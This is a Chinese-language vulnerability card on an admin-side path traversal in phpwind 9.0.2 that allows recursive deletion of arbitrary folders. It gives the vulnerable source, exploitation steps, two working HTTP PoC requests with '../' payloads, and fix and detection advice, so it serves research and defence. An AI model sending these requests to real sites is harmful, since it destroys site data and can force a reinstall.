---
id: web-php-phpwind902-backup-batchdelete-folder-traversal
title: phpwind 9.0.2 后台备份批量删除任意文件夹：escapePath 默认不删 .. 且目录正则未锚尾，files[] 以 ../ 穿越出备份目录递归删除
type: scenario
domain: web
path: web/php
technique: phpwind-backup-batchdelete-escapepath-traversal
tags:
- php
- phpwind
- arbitrary-folder-delete
- path-traversal
- admin
- cms
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
affected_versions: phpwind 9.0.2
verification:
  verified_by: V1370
  verified_at: '2026-12-18T17:45:25+08:00'
  notes: 已对照原文及 9 张图核对：BackupController::batchdeleteAction 105-119 行、WindSecurity::escapePath 默认不过滤 ..、目录分支正则未锚尾、files[]=YXYJjQpA_pw_9-0-2_20190117162037/../../../coolcat/ 与 appcenter delFolder folder=demo/../../../coolcat/ 两处 PoC 均一致；后台数据库还原列表显示版本 9.0.2（原文标题亦标 9.0.2），affected_versions=phpwind 9.0.2 有原文依据；admin_log 见 coolcat 目录 modified/deleted；与同文 delFile 卡为不同入口/不同 sink（WindFolder::rm vs WindFile::del），非同链重复；dedup 与其它 CMS 删除穿越卡均 related
url: /docs/web/php/web-php-phpwind902-backup-batchdelete-folder-traversal/
draft: false
kb_aliases:
- phpwind 9.0.2 任意文件夹删除
- WindSecurity::escapePath 穿越
- WindFolder::rm 递归删除
- backup batchdelete files
- appcenter delFolder 穿越
- phpwind 后台删目录
---

## 一句话结论

phpwind 9.0.2 后台备份管理 `BackupController::batchdeleteAction()` 对 `files[]` 每个值先调 `WindSecurity::escapePath($value)`（默认 `$ifCheck=false`，不过滤 `..`），再用只锚定前缀的正则 `/^\w{8}_pw_([^_]+)_(\d{14})/i` 判为备份目录并 `WindFolder::rm($this->_bakupDir . $value, true)` 递归删除；值只要以 `XXXXXXXX_pw_<版本>_<14位时间戳>` 开头，后面加 `/../../../目标目录/` 即可穿越出备份目录，递归删除站点根目录下任意文件夹（实测删除 coolcat 目录）。同 CMS 的 appcenter `delFolder` 也存在 `folder=demo/../../../coolcat/` 的同类穿越。

## 原理

- `BackupController.php` 105-119 行：

```php
public function batchdeleteAction() {
    $files = $this->getInput('files');
    !$files && $this->showError('BACKUP:name.empty');
    foreach($files as $value){
        $value = WindSecurity::escapePath($value);
        if (!$value) continue;
        if(preg_match('/^(\w{8}_pw_[^_]+_\d{14})(.*)(sql|zip)$/i', $value)){
            $deletePath = $this->_bakupDir . $value;
            WindFile::del($deletePath);
        }elseif (preg_match('/^\w{8}_pw_([^_]+)_(\d{14})/i', $value)) {
            WindFolder::rm($this->_bakupDir . $value,true);
        }
    }
    $this->showMessage('success');
}
```

- `WindSecurity::escapePath($filePath, $ifCheck = false)`：

```php
$_tmp = array("'" => '', '#' => '', '=' => '', '`' => '', '$' => '', '%' => '', '&' => '', ';' => '');
$_tmp['://'] = $_tmp["\0"] = '';
$ifCheck && $_tmp['..'] = '';
if (strtr($filePath, $_tmp) == $filePath) return preg_replace('/[\/\\\]{1,}/i', '/', $filePath);
throw new WindException('[utility.WindSecurity.escapePath] file path is illegal');
```

  - `'..'` 只有传 `$ifCheck=true` 时才进替换表；默认调用是 `escapePath($value)`，`..` 原样保留。
  - 通过检查后只做 `preg_replace('/[\/\\\]{1,}/i', '/', ...)`，把多个斜杠合并成一个，**不解析** `..`。
- **正则缺陷**：文件分支要求结尾是 `sql|zip`（较严）；目录分支 `^\w{8}_pw_([^_]+)_(\d{14})` 只锚开头、不锚结尾，后面任意字符都算匹配。备份目录名形如 `YXYJjQpA_pw_9-0-2_20190117162037`（8 位随机 + `_pw_` + 版本 + `_` + 14 位时间戳），版本段 `([^_]+)` 允许 `.`、`/` 等，因此 `<备份名>/../../../coolcat/` 能通过正则。
- **穿越计算**：`$this->_bakupDir . $value` 例如 `<webroot>/data/backup/YXYJjQpA_pw_9-0-2_20190117162037/../../../coolcat/` → 逐级上到 `<webroot>/coolcat/`，`WindFolder::rm(..., true)` 递归删除整个目录（原文日志显示 `directory modified/deleted: /Users/CoolCat/php/coolcat`）。
- **同类入口**：`/admin.php?m=appcenter&c=app&a=delFolder` 的 `folder` 参数同样未约束 `..`，`folder=demo/../../../coolcat/` 可删根目录下 coolcat 文件夹。

## 触发条件

- phpwind 9.0.2（含该备份逻辑的版本）。
- 管理员已登录后台（带 `csrf_token` 与 `9ef_AdminUser` 等 Cookie）。
- 后台“数据库 → 数据库还原”列表里存在备份目录名可抄（如 `YXYJjQpA_pw_9-0-2_20190117162037`）。
- Web 进程对目标目录有删除权限。

## 利用步骤

1. 后台 数据库 → 数据库还原，读取备份目录名（8 位随机 + `_pw_` + 版本 + 14 位时间戳）。
2. POST `/admin.php?m=backup&c=backup&a=batchdelete`，带 `csrf_token`，提交 `files[]=<备份名>/../../../<目标目录>/`（如 `files[]=YXYJjQpA_pw_9-0-2_20190117162037/../../../coolcat/`）。
3. 服务端 `escapePath` 不删 `..`、目录正则前缀匹配通过 → `WindFolder::rm` 递归删除目标目录，响应 `success`。
4. 另一入口：POST `/admin.php?m=appcenter&c=app&a=delFolder`，`folder=demo/../../../coolcat/`。

## PoC

```http
POST /admin.php?m=backup&c=backup&a=batchdelete HTTP/1.1
Host: 127.0.0.1
Cookie: 9ef_AdminUser=<管理员会话>; csrf_token=bfe6c3a5c955a11a
Content-Type: application/x-www-form-urlencoded

files%5B%5D=YXYJjQpA_pw_9-0-2_20190117162037/../../../coolcat/&csrf_token=bfe6c3a5c955a11a
```

```http
POST /admin.php?m=appcenter&c=app&a=delFolder HTTP/1.1
Host: 127.0.0.1
Cookie: 9ef_AdminUser=<管理员会话>; csrf_token=bfe6c3a5c955a11a
Content-Type: application/x-www-form-urlencoded

csrf_token=bfe6c3a5c955a11a&folder=demo/../../../coolcat/
```

效果：站点根目录下的 `coolcat` 目录被递归删除（日志中 `directory modified/deleted: /Users/CoolCat/php/coolcat`）。

## 变体与关联

- 同 CMS 任意文件删除：[[web-php-phpwind902-appcenter-delfile-arbitrary-file-delete]]。
- 同类「后台备份/附件删除路径穿越」：[[web-php-wuzhicms-attachment-del-url-arbitrary-file-delete]]、[[web-php-oa-dbbackup-del-choice-traversal]]、[[web-php-dedecms-v6-file-manage-delete-path-traversal]]、[[web-php-xdcms-data-delete-path-traversal-unlink-dir]]。
- 配合删除 install.lock 触发重装等后续（参考同类卡）。
- 边界：目录分支的版本段不能含 `_` 且需要存在符合格式的备份名（备份列表可读）；无备份时需先创建备份或改用 appcenter delFolder 入口。

## 检测与防御

- 修复：`escapePath` 默认对 `..` 做处理（所有删除调用改 `escapePath($v, true)` 或把 `..` 列入默认替换表）；删除前 `realpath` 校验目标在备份根目录内；目录分支正则改为 `/^\w{8}_pw_[^_]+_\d{14}$/` 并禁止 `..`、`/` 出现在捕获段。
- 检测：admin_log 中 `files[]`/`folder` 出现 `..`；deleteFile/batchdelete/delFolder 带 `../` 的请求；站点目录被非预期删除的告警。
- 加固：后台最小权限、操作二次确认与审计，PHP 运行账号限制写删范围。
